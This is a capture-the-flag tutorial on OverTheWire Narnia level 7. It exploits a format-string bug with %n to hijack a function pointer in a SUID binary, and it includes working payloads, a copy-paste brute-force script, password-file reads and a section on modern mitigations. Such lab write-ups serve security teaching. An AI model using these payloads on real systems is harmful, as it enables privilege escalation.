---
title: "OverTheWire Narnia — Level 7 → 8"
description: "A step by step tutorial for OverTheWire Narnia Level 7 → 8."
pubDate: "2024-07-04"
slug: "overTheWire-Narnia-Level-7-to-8"
category: "Pwn"
series: "narnia"
seriesOrder: 8
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "format-string", "got-overwrite", "gdb", "suid", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia8.html"
comments: true
readingTime: 7
---

## Login

Use the password you got from **Level 6 → 7** (in my run it was `akhiaziphU`).

```bash
ssh narnia7@narnia.labs.overthewire.org -p 2226
# password: akhiaziphu
```

---

## Task

There’s a single binary **`/narnia/narnia7`** and its source. The program prints two function addresses (`goodfunction` and `hackedfunction`), then **formats our input with `snprintf`**, and finally **calls a function pointer `ptrf`**.

Goal: **redirect execution to `hackedfunction()`** (which sets SUID and spawns `/bin/sh`).

---

## A little bit of Theory

* **Format string vuln**: using `printf`-family with a user-controlled *format string* (no `"%s"` around it) allows write primitives via `%n`.
* **`%n`** stores the number of bytes printed so far **into the address** passed as the corresponding argument.
* **Positional form** `%<index>$n` tells `printf` which *argument slot* to use (1st, 2nd, …) when many things are on the stack.
* We’ll:

  1. Put the **address of `ptrf`** (where the function pointer lives) **into our input** so it sits on the stack,
  2. Pad the output with enough characters so that the byte count equals the **address of `hackedfunction`**,
  3. Use `%<k>$n` to write that count **into `ptrf`**, thus overwriting it with `hackedfunction`’s address.

### Under the Hood: Non-PIE `.text`, `%n` vs. `%hn`, and Stack Layout

A few low-level ELF and ABI details explain why this payload is reliable:

* **Non-PIE `.text` vs. stack ASLR:** `hackedfunction()` sits at `0x08048724`, the classic 32-bit non-PIE executable base (`0x08048000`). Because the binary is not compiled as a Position Independent Executable (PIE), `.text` addresses stay constant across every run—even if stack ASLR shifts where `ptrf` itself lives (`0xffffd638`). Since the program prints `ptrf`'s stack address before `snprintf` runs, our automation script can read `PTRF` dynamically while keeping the padding constant.
* **Why `snprintf` still tracks the full `%134514464d` count:** `snprintf` caps what it copies into its destination buffer, preventing a buffer overflow, yet its formatting engine still counts every character it *would* emit for `%134514464d` and writes that total (`4 + 134514464 = 0x08048724`) into `*ptrf` when it reaches `%2$n`.
* **Single `%n` vs. split `%hn` writes:** Because `0x08048724` (~134.5 million) sits low in the 32-bit address space, formatting that many characters with one `%n` completes in a fraction of a second. If the target address lived high in memory (such as `0xf7xxxxxx` in `libc`, over 4 billion), a single `%n` would overflow a signed 32-bit `int` or stall; real-world exploits split the write into two 16-bit half-words using `%hn` (`short *`) at `ptrf` and `ptrf + 2`.

```text
Stack view during snprintf(..., user_input):
+------------------------------------+
| snprintf internal args             |
+------------------------------------+
| slot #1: unrelated stack word      |  <-- %1$n crashes here (bad pointer)
| slot #2: 0xffffd638 (from argv[1]) |  <-- %2$n dereferences 0xffffd638!
| ...                                |
| ptrf (at 0xffffd638): 0x080486ff   |  <-- overwritten with 0x08048724
+------------------------------------+
```

**Further reading**

* “Format String Exploitation” by scut (classic paper)
* `man 3 printf` (see `%n` and positional parameters)
* Shellcoders Handbook — format strings chapter

---

## Recon

Run the program once:

```bash
cd /narnia
./narnia7 ABCD
```

Example output (addresses differ per box snapshot):

```
goodfunction()  = 0x080486ff
hackedfunction()= 0x08048724

before : ptrf() = 0x080486ff (0xffffd638)
I guess you want to come to the hackedfunction...
Welcome to the goodfunction, but i said the Hackedfunction..
```

Key facts we now have:

* **`hackedfunction` = `0x08048724`**
* **`ptrf` is stored at stack address e.g. `0xffffd638`** (the number in parentheses)

You can also inspect the ELF layout with companion tools before running the exploit:

* **`nm /narnia/narnia7 | grep function`** or **`objdump -d -M intel /narnia/narnia7`** confirms the exact symbol addresses of `goodfunction` and `hackedfunction` and shows the indirect `call` through `ptrf`.
* **`readelf -h /narnia/narnia7`** reports `Type: EXEC (Executable file)` rather than `DYN`, confirming PIE is disabled so `0x08048724` stays fixed across executions.
* **`ltrace /narnia/narnia7 AAAA.%x.%x.%x`** displays the exact `snprintf` call arguments safely with SUID privileges dropped (`AT_SECURE`).

---

## Plan

We want to **write `0x08048724` into `*(void**)0xffffd638`**.

`snprintf` counts how many characters it has printed so far. Our payload will:

1. Begin with the raw little-endian **address of `ptrf`** (so it becomes an argument on the stack).
2. Print a huge **padding** so that the total printed length equals **`0x08048724`** (or the same value minus any already-printed bytes).
3. Use **`%<k>$n`** to write that count into the **k-th** argument (the slot where our address sits).

In my run, 4 bytes have already been “consumed” before the `%n` write, so I used:

```
134514464 = 0x08048720 = 0x08048724 - 4
```

We also have to find the **right positional index**. If `%1$n` crashes, try `%2$n`, `%3$n`, …

---

## Exploit

### 1) Try with `%1$n` (often wrong)

```bash
./narnia7 $(python -c 'print "\x38\xD6\xFF\xFF" + "%134514464d%1$n"')
# Segmentation fault → our address is not at slot #1
```

### 2) Use `%2$n` (worked in my session)

```bash
./narnia7 $(python -c 'print "\x38\xD6\xFF\xFF" + "%134514464d%2$n"')
```

If it succeeds you’ll see the “Way to go!!!!” from `hackedfunction()` and then get a shell:

```bash
whoami
# narnia8
cat /etc/narnia_pass/narnia8
# mohthuphog   ← (this was my password; yours may differ)
```

---

## Why `%2$n`?

On this binary the first stack slot consumed by the format machinery isn’t our injected address. The **second** slot is our `0xffffd638`, so `%2$n` hits the correct pointer. If it didn’t, we’d continue brute-forcing (`%3$n`, `%4$n`, …).
You can verify indexes deterministically instead of brute-forcing crashes by putting a recognizable 4-byte marker at the start and dumping stack words with `%x`:

```bash
./narnia7 'AAAA.%1$x.%2$x.%3$x'
```

Whichever slot prints `41414141` (`"AAAA"` in ASCII hex) is the exact `%<k>$n` index to target—here, slot 2.

---

## Troubleshooting

* **Segfault immediately** → Wrong positional index. Try `%2$n`, `%3$n`, … up to \~10.
* **No shell / still goodfunction()** → Padding count is off. Recalculate:

  * Target count: **`0x08048724`** → decimal **134514468**.
  * Subtract the number of already printed bytes before `%n`. If you begin with the raw 4-byte address, **subtract 4** → **134514464**.
* **Garbage from your shell** → Your terminal ate backslashes. Always use Python to emit **raw bytes** as shown.
* **Addresses differ** → Use the addresses your binary prints (do not copy mine verbatim).
* **NUL byte in `ptrf`'s address?** If the printed `(0xffffd600)` address ends in `00`, `argv[1]` terminates early at the NUL byte. Slightly changing your argument length or adding a dummy environment variable shifts the stack frame by a few bytes to clear `0x00`.

---

## Copy-paste quick run

```bash
cd /narnia

# Replace 0xffffd638 with the 'ptrf' stack address printed by your run
PTRF=$(/narnia/narnia7 test 2>/dev/null | awk '/before : ptrf/ {gsub(/[()]/,""); print $6}')

# Compute padding (target 0x08048724 minus 4)
PAD=134514464

# Try positional slots 1..5 until one works
for k in 1 2 3 4 5; do
  echo "[*] Trying index %${k}\$n at ptr=${PTRF}..."
  /narnia/narnia7 "$(python - <<PY
import sys
ptr = int(sys.argv[1],16)
pad = int(sys.argv[2])
sys.stdout.write(ptr.to_bytes(4,'little'))
sys.stdout.write("%%%dd%%%d\$n" % (pad, int(sys.argv[3])))
PY
"$PTRF" "$PAD" "$k")" && break
done

whoami
cat /etc/narnia_pass/narnia8
```

---

## Password

> From my run, the password for **narnia8** was:

```
mohthuphog
```

(Use the one your box prints.)

---

## Why This Bug Class Disappears on Modern Linux

Turning a single `snprintf` call into an arbitrary function-pointer overwrite requires several legacy conditions to line up at once. Modern Linux compilers and runtime hardening break that chain at multiple stages:

* **Static format literals + `-Werror=format-security`:** Wrapping user input as `snprintf(buf, sizeof(buf), "%s", argv[1])` ensures `%n` is never interpreted. Modern compilers flag non-constant format strings by default, and distributions enable `-Werror=format-security` to reject them at build time.
* **`_FORTIFY_SOURCE` runtime checks:** Compiling with `-O2 -D_FORTIFY_SOURCE=2` replaces `snprintf` with `__snprintf_chk`, which aborts immediately if `%n` appears in a writable format string (such as `argv` on the stack).
* **PIE + Full ASLR:** Compiling with `-fPIE -pie` turns the binary into an `ET_DYN` object whose `.text` addresses—including `hackedfunction`—randomize on every run, breaking fixed decimal padding like `134514464`.
* **Control-Flow Integrity (CFI):** Compiler and hardware CFI checks validate indirect calls like `ptrf()` so execution cannot jump to arbitrary functions outside the expected call-target set.

---

**Congrats 🎉** You just turned a **format-string** bug into a **write-what-where** to hijack a function pointer and win a shell. See you in **Level 8 → 9**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
